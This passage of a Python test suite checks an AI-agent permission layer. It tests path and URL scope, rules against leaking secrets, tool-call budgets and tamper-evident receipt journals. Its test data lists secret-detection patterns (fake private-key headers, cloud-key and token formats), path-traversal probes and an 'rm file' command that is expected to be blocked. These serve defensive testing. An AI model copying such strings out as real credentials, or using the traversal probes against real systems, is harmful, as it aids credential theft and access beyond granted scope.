    assert call(tools[-1], {"path": "https://example.org/doc"}, handler)[0] == "deny"
    call = _matrix_call(project, [*lines, "Never send data out"], tools=tools)
    assert call(tools[0], {"links": ["https://example.org"]}, handler)[0] == "deny"


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_listed_issue_text(project, handler, shell):
    _, call, activate, _ = project
    tool = "mcp__issues__update"
    lines = ["Never read: private/", "Never change: release/", "Never change: .env"]
    activate(lines, tools=[tool])
    for args in (
        {"body": "Steps:\n1. open src/app.py"},
        {"body": "An ordinary sentence with no resources."},
    ):
        assert call(tool, args, handler)[0] == "allow"
    for body in (
        "See https://example.com",
        "See [details](https://example.com/a?q=../other)",
        "Steps:\n1. open private/key",
        "Adjust `release/app.py` please",
        "See https://example.com and update .env.",
        "Check ../outside/file",
    ):
        assert call(tool, {"body": body}, handler)[0] == "deny"
    activate(
        [*lines, "Never send data out"],
        tools=[tool],
        scope=["https://example.com", "https://example.com/*"],
    )
    for body in ("See https://example.com", "Steps:\nopen <https://example.com/a>"):
        assert call(tool, {"body": body}, handler)[0] == "deny"


@pytest.mark.parametrize("handler,shell", ADAPTERS)
@pytest.mark.parametrize("protected", [False, True])
def test_listed_url_scope(project, handler, shell, protected):
    root, call, activate, _ = project
    tool = "mcp__issues__update"
    lines = ["Never change: release/"] if protected else None
    url = "https://example.org/private"
    local = [str(root), f"{root}/*"]
    for scope, expected in (
        (local, "deny"),
        ([], "deny"),
        ([url], "allow"),
        (["https://example.org/*", *local], "allow"),
    ):
        activate(lines, tools=[tool], scope=scope)
        for args in (
            {"url": url},
            {"text": f"See {url}."},
            {"body": f"See [details]({url})"},
            {"items": [f"--url={url}", {url: "title"}]},
            {"message": f"Steps:\nopen <{url}>"},
        ):
            assert call(tool, args, handler)[0] == expected, args
    assert call(tool, {"body": f"{url} and src/a"}, handler)[0] == "allow"
    for value in ("https://other.example/a", "../outside", r"C:\outside\file"):
        assert call(tool, {"files": [url, value]}, handler)[0] == "deny"
    activate(lines, tools=[tool], scope=[url])
    assert call(tool, {"body": f"{url} and src/a"}, handler)[0] == "deny"
    assert call(tool, {"body": f"{url}?extra=1"}, handler)[0] == "deny"


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_listed_native_candidates(project, handler, shell):
    _, call, activate, _ = project
    tool = "mcp__files__read"
    for value, grant in (
        (r"C:\files\note", "c:/files/*"),
        ("C:/files/note", "c:/files/*"),
        (r"\\host\share", "//host/*"),
        ("／outside", "/outside"),
        ("／outside/file", "/outside/*"),
        ("$HOME", "$HOME"),
    ):
        args = {"items": [{"directory": [value]}]}
        activate(["Never publish"], tools=[tool])
        assert call(tool, args, handler)[0] == "deny"
        activate(["Never publish"], tools=[tool], scope=[grant])
        assert call(tool, args, handler)[0] == "allow"
    activate(["Never publish"], tools=[tool], scope=[])
    assert call(tool, {"directory": ["uncreated"]}, handler)[0] == "deny"
    assert call(tool, {"message": "plain text", "count": 2}, handler)[0] == "allow"


def _additional_policy(backend, tool):
    import hashlib

    from vibap.backends.forbid_rules import _canonical_source

    if backend == "native":
        return []
    if backend == "cedar":
        source = f'forbid(principal, action == Action::"{tool}", resource);'
        spec = {"policy_inline": source}
    else:
        rules = [{"id": "blocked", "forbid_when": {"tool_name": tool}}]
        source = _canonical_source(rules)
        spec = {"data_inline": rules}
    return [
        {
            "backend": backend,
            "policy_sha256": hashlib.sha256(source.encode()).hexdigest(),
            **spec,
        }
    ]


@pytest.mark.parametrize("handler,shell", ADAPTERS)
@pytest.mark.parametrize("backend", ["native", "forbid_rules", "cedar"])
@pytest.mark.parametrize("protected", [False, True])
def test_host_composition(project, handler, shell, backend, protected):
    _, call, activate, _ = project
    lines = ["Never delete files"] if protected else None
    args = {"command": "pwd"}
    # Native scope and Protect keep their veto even when other rules abstain.
    policies = _additional_policy(backend, "other")
    activate(lines, tools=[shell], policies=policies)
    assert call(shell, args, handler)[0] == "allow"
    if protected:
        assert call(shell, {"command": "rm file"}, handler)[0] == "deny"
    activate(lines, tools=["other"], policies=policies)
    assert call(shell, args, handler)[0] == "deny"
    if backend != "native":
        activate(lines, tools=[shell], policies=_additional_policy(backend, shell))
        assert call(shell, args, handler)[0] == "deny"
        invalid = [dict(policies[0], policy_sha256="0" * 64)]
        activate(lines, tools=[shell], policies=invalid)
        assert call(shell, args, handler)[0] == "deny"
        if protected:
            tool = "mcp__issues__update"
            activate(lines, tools=[tool], policies=policies)
            assert call(tool, {"body": "hello"}, handler)[0] == "allow"
            activate(lines, tools=[tool], policies=_additional_policy(backend, tool))
            assert call(tool, {"body": "hello"}, handler)[0] == "deny"


@pytest.fixture
def content_policy(tmp_path):
    import hashlib

    from vibap.ardur_profile import write_profile_template
    from vibap.backends.forbid_rules import _canonical_source

    profile = write_profile_template(
        tmp_path / "personal.md", template="personal-firewall"
    )
    rules = load_ardur_profile(profile).forbid_rules
    return [
        {
            "backend": "forbid_rules",
            "data_inline": rules,
            "policy_sha256": hashlib.sha256(
                _canonical_source(rules).encode()
            ).hexdigest(),
        }
    ]


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_secret_payloads(project, content_policy, handler, shell):
    _, call, activate, _ = project
    tool = "mcp__local__write"
    activate(["Never publish"], tools=[tool, shell], policies=content_policy)
    header = "-----BEGIN PGP PRIVATE KEY BLOCK-----"
    for field in ("message", "old_string"):
        assert call(tool, {field: header}, handler)[0] == "deny"
        assert call(tool, {"batch": [{field: header}]}, handler)[0] == "deny"
        assert call(tool, {field: "hello"}, handler)[0] == "allow"
    secret = "0123456789abcdef" * 2
    for payload in (
        header,
        {"client_secret": secret},
        {"d": "private", "kty": "RSA"},
        {"target": header},
    ):
        assert call(tool, {"batch": [{"message": payload}]}, handler)[0] == "deny"
    assert call(tool, {"batch": [{"message": "hello"}]}, handler)[0] == "allow"
    assert call(shell, {"command": f"echo '{header}'"}, handler)[0] == "deny"
    assert (
        call(shell, {"command": f"echo 'custom_key={secret}'"}, handler)[0] == "allow"
    )


def test_secret_patch_and_edits(project, content_policy):
    _, call, activate, _ = project
    activate(["Never publish"], policies=content_policy)
    header = "-----BEGIN OPENSSH PRIVATE KEY-----"
    for field in ("input", "patch", "command"):
        for sign, expected in (("+", "deny"), ("-", "allow"), (" ", "allow")):
            patch = f"*** Begin Patch\n*** Update File: note\n@@\n{sign}{header}\n+safe\n*** End Patch"
            assert call("apply_patch", {field: patch}, handle_host_event)[0] == expected
    for old, new, expected in ((header, "safe", "allow"), ("safe", header, "deny")):
        edit = {"old_string": old, "new_string": new}
        args = {"file_path": "note", **edit}
        assert call("Edit", {"file_path": "note", **edit})[0] == expected
        assert call("MultiEdit", {"file_path": "note", "edits": [edit]})[0] == expected
        for handler, _ in ADAPTERS[1:]:
            assert call("edit_file", args, handler)[0] == expected
        assert call("replace", args, handle_pre_tool_call)[0] == expected
    assert call("Write", {"file_path": "note", "old_string": header})[0] == "deny"


def _everyday_lines():
    import base64
    import hashlib
    import uuid

    for i in range(12):
        digest = hashlib.sha256(f"artifact-{i}".encode()).digest()
        encoded = base64.b64encode(digest).decode()
        yield f'href="/docs/getting-started/install/{i}"'
        yield f'path = "src/components/Button{i}/index.tsx"'
        yield f'private_key_path: "src/components/Button{i}/index.tsx"'
        yield f'url = "https://docs.example.org/v{i}/guide"'
        yield f"from myproject.settings.production{i} import LOGGING"
        yield f'import Button from "./components/Button{i}/index.tsx"'
        yield f'checksum = "{digest.hex()}"'
        yield f'revision = "{digest.hex()[:40]}"'
        yield f'token_id = "{uuid.UUID(bytes=digest[:16])}"'
        yield f'src="data:image/png;base64,{encoded}"'
        yield f".button-{i} {{ background: url('/images/icons/main.svg'); }}"
        yield f'DJANGO_SETTINGS_MODULE = "myproject.settings.production{i}"'
        yield f'auth_host: "login-{i}.production.example.org"'
        yield f"callback=handle_incoming_message_event_{i}"
        yield f'integrity="sha384-{encoded}"'
        yield f'public_key="sha256-{encoded}"'
        yield f'private_key_digest="sha256:{digest.hex()}"'
        yield f"npm_package_version=1.2.{i}"
        yield f"npm_config_registry=https://registry.example.org/{i}"
        yield f"region=asia-southeast{i}"


def _secret_lines():
    value = "0123456789abcdef" * 2
    for kind in ("RSA", "OPENSSH", "ENCRYPTED", "EC", "PGP"):
        suffix = " BLOCK" if kind == "PGP" else ""
        yield f"-----BEGIN {kind} PRIVATE KEY{suffix}-----"
    yield "PuTTY-User-Key-File-3: ssh-ed25519"
    yield '{"d": "example", "kty": "RSA"}'
    yield "Authorization: Bearer example"
    yield 'api_key="example"'
    yield "password = 'short'"
    yield 'password = "a!b"'
    yield 'access_token = "token"'
    yield 'token = "eyJhbGciOi....eyJzdWIi....SflKx..."'
    yield 'token = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjMifQ.SflKxwRJSMeKKF2QT4"'
    yield "session_token: aBcD904PQz.xyZ_8fU2Y5.nM_k95an"
    yield 'auth = "eyJhbGciOiJIUzI1NiJ9.payload.signature"'
    yield "aws_secret_access_key = wJalrXUtnFEMI/K7MDENG/..."
    yield "aws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    yield 'client_secret: "aB1cD2eF3gH4/iJ5kL6mN7oP8+"'
    yield 'secret = "abcde/fghijklmnopqrstuvwxyz="'
    for prefix in (
        "AKIA",
        "ASIA",
        "ghp_",
        "npm_",
        "xoxb-",
        "sk-",
        "sk_live_",
        "rk_live_",
    ):
        yield prefix + ("A" * (16 if prefix in {"AKIA", "ASIA"} else 36))
    for name in (
        "app_key",
        "token",
        "client_secret",
        "password",
        "credential",
        "auth",
        "private",
        "bearer",
    ):
        yield f'{name} = "{value}"'
        yield f"{name}: {value}"
        yield f'{{"{name}": "{value}"}}'


def test_personal_content_corpora(project, content_policy):
    _, call, activate, _ = project
    activate(None, tools=["Write"], policies=content_policy)
    ordinary = list(_everyday_lines())
    secrets = list(_secret_lines())
    assert len(set(ordinary)) == 240
    assert len(set(secrets)) == 52
    ordinary.extend(
        [
            "password = None",
            "password = getpass()",
            "access_token = token",
            "api_key=example",
        ]
    )
    for expected, lines in (("allow", ordinary), ("deny", secrets)):
        for index, line in enumerate(lines):
            status, reason = call(
                "Write",
                {"file_path": "note", "content": line},
                session_id=f"content-{expected}-{index}",
            )
            assert status == expected, (index, reason)
            if expected == "deny":
                assert "personal_secret_like_content" in reason
                assert line not in reason


@pytest.mark.parametrize("handler", [handle_host_event, handle_pre_tool_call])
@pytest.mark.parametrize("per_class", [False, True])
def test_host_journal_budget(project, handler, per_class, tmp_path):
    root, _, activate, _ = project
    activate(
        lines=None,
        limit=5 if per_class else 1,
        class_limits={"none": 1} if per_class else {},
    )
    event = {
        "tool_name": "read_file",
        "tool_input": {"path": str(root / "ARDUR.md")},
        "cwd": str(root),
        "session_id": "budget",
    }
    for status, code in (("allow", 0), ("deny", 2)):
        result = subprocess.run(
            [
                sys.executable,
                "-m",
                handler.__module__,
                "--keys-dir",
                str(tmp_path / "keys"),
            ],
            text=True,
            input=json.dumps(event),
            capture_output=True,
            timeout=15,
        )
        assert result.returncode == code
        assert json.loads(result.stdout)["status"] == status


@pytest.mark.parametrize("handler", [handle_host_event, handle_pre_tool_call])
def test_invalid_host_journal_blocks(project, handler, tmp_path):
    root, call, _, _ = project
    args = {"path": str(root / "ARDUR.md")}
    assert call("read_file", args, handler)[0] == "allow"
    (journal,) = tmp_path.rglob("receipts.jsonl")
    original = journal.read_bytes()
    try:
        journal.write_bytes(b"invalid\n" + original)
        assert call("read_file", args, handler)[0] == "deny"
        assert journal.read_bytes() == b"invalid\n" + original
    finally:
        journal.write_bytes(original)


@pytest.mark.parametrize("handler", [handle_host_event, handle_pre_tool_call])
@pytest.mark.parametrize("per_class", [False, True])
def test_host_budget_spans_sessions(project, handler, per_class, tmp_path):
    root, call, activate, public = project
    args = {"path": str(root / "ARDUR.md")}
    activate(
        lines=None,
        limit=5 if per_class else 1,
        class_limits={"none": 1} if per_class else {},
    )
    assert call("read_file", args, handler, session_id="first")[0] == "allow"
    assert call("read_file", args, handler, session_id="second")[0] == "deny"

    activate(lines=None, limit=1)
    assert call("read_file", args, handler, session_id="first")[0] == "allow"
    assert call("read_file", args, handler, session_id="third")[0] == "deny"
    traces = {}
    for path in tmp_path.rglob("receipts.jsonl"):
        receipts = verify_chain(path.read_text().splitlines(), public)
        assert len({r["grant_id"] for r in receipts}) == 1
        traces.setdefault(receipts[0]["trace_id"], []).append(receipts)
        assert len({r["run_nonce"] for r in receipts}) == 1
    assert set(traces) == {"first", "second", "third"}
    assert len({rows[0]["grant_id"] for rows in traces["first"]}) == 2
    assert (
        len({rows[0]["run_nonce"] for group in traces.values() for rows in group}) == 4
    )


@pytest.mark.parametrize("handler", [handle_host_event, handle_pre_tool_call])
def test_host_budget_long_shared_history(project, handler, tmp_path):
    root, call, activate, public = project
    activate(lines=None, limit=60)
    args = {"path": str(root / "ARDUR.md")}
    sessions = ("first", "second")
    for _ in range(30):
        for session in sessions:
            assert call("read_file", args, handler, session_id=session)[0] == "allow"
    for session in sessions:
        status, reason = call("read_file", args, handler, session_id=session)
        assert status == "deny"
        assert "60/60 tool calls used" in reason

    chains = [
        verify_chain(path.read_text().splitlines(), public)
        for path in tmp_path.rglob("receipts.jsonl")
    ]
    assert len(chains) == 2
    assert {chain[0]["trace_id"] for chain in chains} == set(sessions)
    assert len({r["grant_id"] for chain in chains for r in chain}) == 1
    for chain in chains:
        assert {r["trace_id"] for r in chain} == {chain[0]["trace_id"]}
        assert [r["verdict"] for r in chain] == ["compliant"] * 30 + ["violation"]


@pytest.mark.parametrize("handler", [handle_host_event, handle_pre_tool_call])
def test_host_budget_concurrent_sessions(project, handler, tmp_path):
    from concurrent.futures import ThreadPoolExecutor
    from threading import Barrier

    root, _, activate, _ = project
    activate(lines=None, limit=1)
    start = Barrier(2, timeout=15)

    def invoke(session):
        event = {
            "tool_name": "read_file",
            "tool_input": {"path": str(root / "ARDUR.md")},
            "cwd": str(root),
            "session_id": session,
        }
        start.wait()
        result = subprocess.run(
            [
                sys.executable,
                "-m",
                handler.__module__,
                "--keys-dir",
                str(tmp_path / "keys"),
            ],
            text=True,
            input=json.dumps(event),
            capture_output=True,
            timeout=15,
        )
        return result.returncode, json.loads(result.stdout)["status"]

    with ThreadPoolExecutor(max_workers=2) as pool:
        assert sorted(pool.map(invoke, ("one", "two"))) == [(0, "allow"), (2, "deny")]


@pytest.mark.parametrize("handler", [handle_host_event, handle_pre_tool_call])
def test_host_budget_corrupt_sibling_trace_blocks(project, handler, tmp_path):
    root, call, activate, _ = project
    args = {"path": str(root / "ARDUR.md")}
    assert call("read_file", args, handler, session_id="one")[0] == "allow"
    (journal,) = tmp_path.rglob("receipts.jsonl")
    original = journal.read_bytes()
    try:
        journal.write_bytes(b"invalid\n" + original)
        assert call("read_file", args, handler, session_id="two")[0] == "deny"
        assert list(tmp_path.rglob("receipts.jsonl")) == [journal]
        activate()
        assert call("read_file", args, handler, session_id="one")[0] == "allow"
    finally:
        journal.write_bytes(original)


@pytest.mark.parametrize("handler", [handle_host_event, handle_pre_tool_call])
def test_host_budget_expired_while_waiting_never_reads(project, handler, monkeypatch):
    from contextlib import contextmanager
    from types import SimpleNamespace

    from vibap import hook_run_nonce

    root, call, _, _ = project
    args = {"path": str(root / "ARDUR.md")}
    assert call("read_file", args, handler, session_id="first")[0] == "allow"
    adapter = sys.modules[handler.__module__]
    lock = adapter._locked

    @contextmanager
    def delayed_lock(state):
        with lock(state):
            monkeypatch.setattr(
                hook_run_nonce, "time", SimpleNamespace(time=lambda: float("inf"))
            )
            yield

    def unexpected_read(*args, **kwargs):
        pytest.fail("expired passport reached journal accounting")

    monkeypatch.setattr(adapter, "_locked", delayed_lock)
    monkeypatch.setattr(hook_run_nonce, "read_journal_unlocked", unexpected_read)
    assert call("read_file", args, handler, session_id="second")[0] == "deny"


@pytest.mark.parametrize("handler", [handle_host_event, handle_pre_tool_call])
@pytest.mark.parametrize("damage", ["unreadable", "wrong-grant"])
def test_host_budget_rejects_untrusted_sibling(project, handler, tmp_path, damage):
    root, call, activate, _ = project
    args = {"path": str(root / "ARDUR.md")}
    assert call("read_file", args, handler, session_id="shared")[0] == "allow"
    (previous,) = tmp_path.rglob("receipts.jsonl")
    activate()
    assert call("read_file", args, handler, session_id="shared")[0] == "allow"
    (current,) = set(tmp_path.rglob("receipts.jsonl")) - {previous}
    original = current.read_bytes()
    try:
        if damage == "unreadable":
            current.unlink()
            current.mkdir()
        else:
            current.write_bytes(previous.read_bytes())
        assert call("read_file", args, handler, session_id="next")[0] == "deny"
        activate()
        assert call("read_file", args, handler, session_id="next")[0] == "allow"
    finally:
        if current.is_dir():
            current.rmdir()
        current.write_bytes(original)


@pytest.mark.parametrize("handler", [handle_host_event, handle_pre_tool_call])
@pytest.mark.parametrize(
    "rotate", [False, True], ids=["expired-history", "rotated-key"]
)
def test_host_budget_ignores_previous_grant(handler, tmp_path, monkeypatch, rotate):
    import time
    from datetime import datetime

    import jwt.api_jwt
    from vibap.receipt import ReceiptChainError

    chains = tmp_path / "chains"
    monkeypatch.setenv("ARDUR_GEMINI_HOOK_DIR", str(chains))
    monkeypatch.setenv("ARDUR_CODEX_APP_SERVER_DIR", str(chains))
    keys = tmp_path / "keys"
    mission = MissionPassport(
        agent_id="local",
        mission="read",
        allowed_tools=["read_file"],
        resource_scope=[f"{tmp_path}/*"],
        cwd=str(tmp_path),
        max_tool_calls=1,
    )
    event = {
        "session_id": "reused",
        "cwd": str(tmp_path),
        "tool_name": "read_file",
        "tool_input": {"path": str(tmp_path / "file")},
    }
    private, public = generate_keypair(keys_dir=keys)
    monkeypatch.setenv("ARDUR_MISSION_PASSPORT", issue_passport(mission, private))
    assert handler(event, keys_dir=keys)["status"] == "allow"
    (old,) = chains.rglob("receipts.jsonl")
    tokens = old.read_text().splitlines()
    verify_chain(tokens, public)
    if rotate:
        private, public = generate_keypair(force=True, keys_dir=keys)
    else:
        future = time.time() + 31 * 86400

        class FutureClock(datetime):
            @classmethod
            def now(cls, tz=None):
                return cls.fromtimestamp(future, tz)

        monkeypatch.setattr(time, "time", lambda: future)
        monkeypatch.setattr(jwt.api_jwt, "datetime", FutureClock)
        assert handler(event, keys_dir=keys)["status"] == "deny"
    with pytest.raises(ReceiptChainError):
        verify_chain(tokens, public, verify_expiry=False)
    monkeypatch.setenv("ARDUR_MISSION_PASSPORT", issue_passport(mission, private))
    assert handler(event, keys_dir=keys)["status"] == "allow"
    assert handler(event, keys_dir=keys)["status"] == "deny"
    assert old.read_text().splitlines() == tokens


@pytest.mark.parametrize("handler", [handle_host_event, handle_pre_tool_call])
def test_host_budget_never_scans_other_grants(project, handler, tmp_path, monkeypatch):
    from pathlib import Path

    from vibap import hook_run_nonce

    root, call, activate, _ = project
    args = {"path": str(root / "ARDUR.md")}
    for i in range(200):
        activate(lines=None)
        assert call("read_file", args, handler, session_id=str(i))[0] == "allow"
    previous = list(tmp_path.rglob("receipts.jsonl"))
    assert len(previous) == 200
    adapter = previous[0].parents[2]
    old_grants = {path.parents[1] for path in previous}
    assert len(old_grants) == 200
    iterdir = Path.iterdir
    read = hook_run_nonce.read_journal_unlocked
    reads = []

    def checked_iterdir(directory):
        assert directory != adapter and directory not in old_grants
        return iterdir(directory)

    def checked_read(path, **kwargs):
        assert path.parents[1] not in old_grants
        reads.append(path)
        return read(path, **kwargs)

    activate(lines=None, limit=1)
    with monkeypatch.context() as patch:
        patch.setattr(Path, "iterdir", checked_iterdir)
        patch.setattr(hook_run_nonce, "read_journal_unlocked", checked_read)
        assert call("read_file", args, handler, session_id="0")[0] == "allow"
        assert len(reads) <= 1
        assert call("read_file", args, handler, session_id="1")[0] == "deny"
        assert len(reads) <= 3
